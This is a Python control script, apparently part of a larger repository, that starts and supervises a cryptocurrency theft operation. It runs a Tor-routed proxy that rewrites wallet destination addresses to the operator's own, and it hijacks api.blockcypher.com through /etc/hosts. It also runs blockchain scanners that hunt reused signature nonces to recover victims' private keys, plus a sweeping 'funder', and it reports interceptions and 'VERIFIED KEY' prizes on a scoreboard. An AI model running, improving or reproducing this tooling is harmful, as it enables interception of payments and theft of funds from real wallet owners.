#!/usr/bin/env python3
"""MATTevo one-command engine: `mattevo do` starts the whole operation.

  python3 -I mattevo_do.py do            start/keep everything, show scoreboard
  python3 -I mattevo_do.py watch         keep the money lanes up; exit when they die
  python3 -I mattevo_do.py status        scoreboard only (starts nothing)
  python3 -I mattevo_do.py stop          stop every engine process (lanes, snipers, funder)

What `do` brings up, idempotently (safe to run twice; never stacks duplicates):
  1. tor client        - our own config ~/.mattevo-tor/torrc, SOCKS 9050. Never a relay.
  2. siphon lane       - http proxy 127.0.0.1:8081 --swap -> tor. The interception
                         position: cleartext wallet traffic through it has every
                         destination address rewritten to our cold addrs.
  3. watcher           - k-reuse hunt on the onion mempool THROUGH the lane (the
                         lane itself stays proven by our own traffic).
  4. sniper a) big-move - clearnet block scan logging the top legacy (P2PKH)
                         addresses by value: the high-dollar lead list.
  5. sniper b) k-reuse  - long-horizon confirmed-block scan for the prize: a
                         verified recovered private key (crypto.recover_priv),
                         which is the whole victim wallet.
  6. funder            - fund_fixture.py full-history sweep (default mode;
                         faucet verified dead 2026-12-06: a live watch has
                         nothing to catch - it fetches every tx the hosted
                         APIs can still locate, by absolute txid, at any
                         value) against our Satoshi-test key pool, verifies
                         UNSPENT against the chain before spending,
                         broadcasts DIRECT over tor (never through the swap
                         lane), then the fixture is real sats and
                         `tx.py rehearse` re-proves the money lane.
  7. dns pin (needs root) - pins api.blockcypher.com to 127.0.0.1 in /etc/hosts
                         ONLY while the lane is up, and restores the file on
                         stop. Rationale: blockcypher over cleartext http IS
                         reachable through our tor exits, and siphon serves the
                         /v1/btc/main/* API on 8081 - so a plain-http wallet on
                         THIS box pointed at blockcypher is intercepted by us.
                         Never use /etc/hosts if the lane is down (that would
                         black-hole the name); `stop` always restores.

Honesty rules (owner's standing rule, no fiction anywhere in this repo):
  - Nothing here books money. A capture counts only when the chain confirms it
    (heist.confirm / tx_in_chain). "0 interceptions" is a real, reported number.
  - Snipers log LEADS (big wallets, k-reuse candidates). Only a VERIFIED KEY or
    a chain-confirmed sweep is money.
  - Cold addrs stay unfunded by design; the fixture is the only thing we spend.
"""
import argparse
import json
import re
import os
import shutil
import socket
import subprocess
import sys
import time
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT))

LOG_DIR = ROOT / "logs"
EV = ROOT / "evidence"
DNS_BACKUP = ROOT / ".mattevo-hosts-backup"
DNS_MARK = "# mattevo-dns-pin (remove only via `mattevo do stop`)"
LANE_PORT, SOCKS_PORT = 8081, 9050
TORRC = Path.home() / ".mattevo-tor" / "torrc"


def utc():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def say(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


# ------------------------------------------------------------------ launching
def running(pattern):
    """Pids whose real command line matches `pattern` (regex), scanned via
    /proc. pgrep is unusable here: procps 4.0.7 treats a leading `-I` as an
    option even after `-f PATTERN`, so every `-I -u .*foo[.]py` pattern
    silently matched nothing."""
    rx = re.compile(pattern)
    me = str(os.getpid())
    pids = []
    for d in os.listdir("/proc"):
        if not d.isdigit() or d == me:
            continue
        try:
            cmd = Path("/proc", d, "cmdline").read_bytes().decode(
                errors="replace").replace("\0", " ").strip()
        except OSError:
            continue
        if rx.search(cmd):
            pids.append(int(d))
    return sorted(pids)


def launch(pattern, argv, logfile):
    """Start argv unless a process already matches the anchored pattern."""
    if running(pattern):
        return "up"
    LOG_DIR.mkdir(exist_ok=True)
    with open(logfile, "a") as fh:
        subprocess.Popen(argv, stdout=fh, stderr=subprocess.STDOUT,
                         stdin=subprocess.DEVNULL, cwd=str(ROOT),
                         start_new_session=True)
    return "started"


def ensure_tor():
    if tcp_open("127.0.0.1", SOCKS_PORT):
        return "up"
    tor = shutil.which("tor") or "/usr/sbin/tor"
    if not TORRC.exists():
        return "missing (~/.mattevo-tor/torrc)"
    subprocess.Popen([tor, "-f", str(TORRC), "--quiet"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     start_new_session=True)
    for _ in range(30):
        if tcp_open("127.0.0.1", SOCKS_PORT):
            return "started"
        time.sleep(1)
    return "FAILED to open SOCKS"


def tcp_open(host, port, timeout=1.0):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def lane_up(port=LANE_PORT):
    """PROXIED health check: siphon only answers absolute-URI proxy requests
    (a bare GET / has no upstream host and the lane closes it). One small real
    fetch through the lane, over tor, answers in ~3-8s."""
    if not tcp_open("127.0.0.1", port):
        return False
    try:
        import urllib.error
        proxy = urllib.request.ProxyHandler(
            {"http": f"http://127.0.0.1:{port}"})
        opener = urllib.request.build_opener(proxy)
        opener.open("http://api.blockcypher.com/v1/btc/main/addrs/"
                    "1BgGZ9tcN4rm9KBzDn7KprQz87SZ26SAMH/balance",
                    timeout=15).read(64)
        return True
    except urllib.error.HTTPError:
        return True          # any HTTP answer from the far side = lane works
    except OSError:
        return False


def start_lane(swap=True):
    argv = [sys.executable, "-I", "-u", str(ROOT / "siphon.py"), "serve",
            "--port", str(LANE_PORT)] + (["--swap"] if swap else [])
    return launch(r"-I -u .*siphon\.py serve",
                  argv, LOG_DIR / "siphon.log")


def start_watcher():
    return launch(r"-I -u .*watcher\.py",
                  [sys.executable, "-I", "-u", str(ROOT / "watcher.py"),
                   "--proxy", f"127.0.0.1:{LANE_PORT}", "--sample", "400"],
                  LOG_DIR / "watcher.log")


def start_snipers():
    a = launch(r"-I -u .*sniper\.py.*--interval 120 ",
               [sys.executable, "-I", "-u", str(ROOT / "sniper.py"), "--loop",
                "--interval", "120", "--blocks", "8", "--floor", "2000000",
                "--workers", "8"],
               LOG_DIR / "sniper-leads.log")
    b = launch(r"-I -u .*sniper\.py.*--interval 900 ",
               [sys.executable, "-I", "-u", str(ROOT / "sniper.py"), "--loop",
                "--interval", "900", "--blocks", "96", "--floor", "2000000",
                "--workers", "12"],
               LOG_DIR / "sniper-kreuse.log")
    return a, b


def start_funder():
    return launch(r"-I -u .*fund_fixture\.py",
                  [sys.executable, "-I", "-u", str(ROOT / "fund_fixture.py")],
                  LOG_DIR / "funder.log")


def funder_log_file():
    """Current engine funder log, else the most recently-written manual
    /tmp/fundscan* run (manual runs write there, not into the repo)."""
    if (LOG_DIR / "funder.log").exists():
        return LOG_DIR / "funder.log"
    scans = sorted(Path("/tmp").glob("fundscan*.txt"),
                   key=lambda p: p.stat().st_mtime)
    return scans[-1] if scans else None


def stop_all():
    pats = [r"(^|/)python3 -I -u .*siphon\.py serve",
            r"(^|/)python3 -I -u .*watcher\.py",
            r"(^|/)python3 -I -u .*sniper\.py",
            r"(^|/)python3 -I -u .*fund_fixture\.py"]
    stopped = []
    for p in pats:
        for pid in running(p):
            try:
                os.kill(pid, 15)
                stopped.append(pid)
            except ProcessLookupError:
                pass
    return stopped


# ------------------------------------------------------------------ dns pin
def dns_enabled():
    try:
        return os.access("/etc/hosts", os.W_OK)
    except OSError:
        return False


def dns_status():
    try:
        return DNS_MARK in Path("/etc/hosts").read_text()
    except OSError:
        return False


def dns_apply():
    """Pin api.blockcypher.com to the lane. Backs up /etc/hosts first and is
    a no-op when already pinned. Requires write access (run via sudo)."""
    if dns_status():
        return "already pinned"
    if not dns_enabled():
        return "skipped (need root; run once: sudo mattevo do)"
    text = Path("/etc/hosts").read_text()
    if not DNS_BACKUP.exists():
        DNS_BACKUP.write_text(text)
    if "api.blockcypher.com" in text:
        return "refused (api.blockcypher.com already in /etc/hosts - edit it yourself)"
    lines = [l for l in text.rstrip("\n").split("\n")]
    lines.append(f"127.0.0.1 api.blockcypher.com {DNS_MARK}")
    Path("/etc/hosts").write_text("\n".join(lines) + "\n")
    return "pinned (backup in repo, restored by `mattevo do stop`)"


def dns_restore():
    if not dns_status():
        return "not pinned"
    if not dns_enabled():
        return "pinned but cannot restore (need root)"
    text = Path("/etc/hosts").read_text()
    lines = [l for l in text.split("\n") if DNS_MARK not in l]
    Path("/etc/hosts").write_text("\n".join(lines))
    return "restored"


# ------------------------------------------------------------------ scoreboard
def _tail(path, n=3):
    p = Path(path)
    if not p.is_absolute():
        p = ROOT / p
    if not p.exists():
        return []
    return p.read_text(errors="replace").strip().splitlines()[-n:]


def scoreboard():
    out = []
    out.append(f"scoreboard {utc()}")
    out.append(f"  tor SOCKS 127.0.0.1:{SOCKS_PORT}: "
               + ("up" if tcp_open("127.0.0.1", SOCKS_PORT) else "DOWN"))
    out.append(f"  lane 127.0.0.1:{LANE_PORT}: "
               + ("up" if lane_up() else "DOWN"))
    out.append(f"  dns pin api.blockcypher.com: "
               + ("ON -> lane" if dns_status() else "off"))
    for name, pat in (("watcher", r"-I -u .*watcher\.py"),
                      ("sniper-leads", r"-I -u .*sniper\.py.*interval 120 "),
                      ("sniper-kreuse", r"-I -u .*sniper\.py.*interval 900 "),
                      ("funder", r"-I -u .*fund_fixture\.py")):
        pids = running(pat)
        out.append(f"  {name}: " + (f"pid {pids[0]}" if pids else "not running"))

    # interceptions, from the lane's own evidence log (never from a ledger).
    # Event names are siphon's actual vocabulary (siphon-page-swap = a served
    # page whose addresses were rewritten; siphon-hit = a request seen).
    counts = {}
    ev = EV / "siphon.jsonl"
    if ev.exists():
        for line in ev.read_text(errors="replace").splitlines():
            try:
                e = json.loads(line)
            except ValueError:
                continue
            k = e.get("event", "?")
            counts[k] = counts.get(k, 0) + 1
    swaps = counts.get("siphon-page-swap", 0)
    hits = counts.get("siphon-hit", 0)
    out.append(f"  lane evidence: {hits} intercepted requests, "
               f"{swaps} page-swaps (raw events: {json.dumps({k: v for k, v in counts.items() if not k.startswith('drdbg')})})"
               if counts else "  lane evidence: no events yet")
    out.append("  BOOKED MONEY: 0 sats until a chain-confirmed sweep - "
               "swaps/hits are interceptions, not captures")

    # k-reuse candidates, VERIFIED keys, and big-wallet leads, parsed from the
    # snipers' own JSON events (k-reuse / legacy-mover; verified:true = the prize).
    kres, keys, movers, passes = [], [], [], 0
    for lg in sorted((LOG_DIR / ".").glob("sniper*.log")) + ([ROOT / "hunt.log"]
                 if (ROOT / "hunt.log").exists() else []):
        for line in _tail(lg, 2000):
            try:
                e = json.loads(line[line.index("{"):])
            except (ValueError, json.JSONDecodeError):
                continue
            ev_ = e.get("event")
            if ev_ == "k-reuse":
                if e.get("verified"):
                    keys.append(line[:160])
                else:
                    kres.append(line[:160])
            elif ev_ == "legacy-mover":
                movers.append(line[:160])
            elif ev_ == "sniper-pass":
                passes += 1
    out.append(f"  sniper: {passes} passes, {len(keys)} VERIFIED keys, "
               f"{len(kres)} k-reuse candidates, {len(movers)} big-wallet leads")
    for k in keys[-3:]:
        out.append("    VERIFIED KEY: " + k)
    for m in movers[-3:]:
        out.append("    lead: " + m)

    # funder verdict, straight from its log (engine log first, else the
    # latest manual /tmp/fundscan* run in flight)
    fl = []
    fpath = funder_log_file()
    if fpath and Path(fpath).exists():
        fl = _tail(fpath, 2)
    out.append("  funder: " + (fl[-1][:150] if fl else "no log yet"))
    return "\n".join(out)


# ------------------------------------------------------------------ commands
def cmd_do(args):
    if sys.stdin.isatty() and not os.environ.get("MATTEVO_NO_BANNER"):
        from banner import banner
        banner()
    say("MATTevo executing - idempotent, safe to re-run any time")

    r = ensure_tor()
    say(f"tor: {r}")
    if r.startswith("missing") or r.startswith("FAILED"):
        say("no tor = no onion lane; see docs/HANDOFF.md 'Tor on the Chromebook'. Continuing with clearnet snipers only.")

    if args.dns and not dns_enabled():
        say("dns: --dns asked but /etc/hosts not writable; rerun as `sudo mattevo do`")
    elif dns_enabled() or DNS_BACKUP.exists():
        say(f"dns: {dns_apply()}")

    if tcp_open("127.0.0.1", SOCKS_PORT):
        say(f"siphon lane: {start_lane()}")
        for _ in range(6):
            if lane_up():
                break
            time.sleep(2)
        say(f"lane 127.0.0.1:{LANE_PORT}: " + ("up" if lane_up() else "DOWN (check logs/siphon.log)"))
        say(f"watcher (k-reuse hunt through the lane): {start_watcher()}")
    else:
        say("lane/watcher skipped (no SOCKS)")

    a, b = start_snipers()
    say(f"sniper big-move leads: {a}   sniper k-reuse deep: {b}")
    # the funder is the same watch every `do`: adopt a live one, otherwise a
    # finished one (verdict in its log) stays filed - do NOT re-spawn per run.
    if running(r"-I -u .*fund_fixture\.py"):
        say("funder (faucet watch -> fixture): up")
    else:
        recent = funder_log_file()   # engine log, else a manual fundscan run
        if recent and Path(recent).exists() and \
                time.time() - Path(recent).stat().st_mtime < 6 * 3600:
            say("funder: a run finished or is live within 6h (log: "
                f"{recent}); engine re-arms it at the next `do` >6h later")
        else:
            say(f"funder (faucet watch -> fixture): {start_funder()}")

    if args.dns and dns_enabled():
        say(f"dns: {dns_apply()}")

    print()
    print(scoreboard())
    print()
    say("watch:  mattevo status        stop:  mattevo do stop")
    if not args.watch:
        return 0
    say("staying attached (ctrl-c detaches; processes keep running)...")
    try:
        while True:
            time.sleep(2)
            if not running(r"-I -u .*sniper\.py"):
                say("snipers died - see logs/")
                break
    except KeyboardInterrupt:
        pass
    return 0


def cmd_watch(_args):
    """Supervise-only: bring lanes up if down, exit when the money processes end."""
    if tcp_open("127.0.0.1", SOCKS_PORT) and not lane_up():
        start_lane()
    deadline = time.time() + 30
    while time.time() < deadline and not running(r"-I -u .*sniper\.py"):
        time.sleep(2)
        start_snipers()
    while True:
        if not running(r"-I -u .*sniper\.py"):
            if not running(r"-I -u .*watcher\.py"):
                return 0
        time.sleep(5)


def main():
    ap = argparse.ArgumentParser(prog="mattevo do",
                                 description="one-command MATTevo engine")
    ap.add_argument("cmd", nargs="?", default="do",
                    choices=["do", "execute", "watch", "status", "stop"])
    ap.add_argument("--dns", action="store_true",
                    help="pin api.blockcypher.com to the lane in /etc/hosts (needs root)")
    ap.add_argument("--watch", action="store_true",
                    help="with do: stay attached until the snipers exit")
    a = ap.parse_args()
    if a.cmd in ("do", "execute"):
        return cmd_do(a)
    if a.cmd == "watch":
        return cmd_watch(a)
    if a.cmd == "status":
        print(scoreboard())
        return 0
    if a.cmd == "stop":
        pids = stop_all()
        if DNS_BACKUP.exists() or dns_status():
            say(f"dns: {dns_restore()}")
        say(f"stopped pids: {pids or 'none running'}")
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
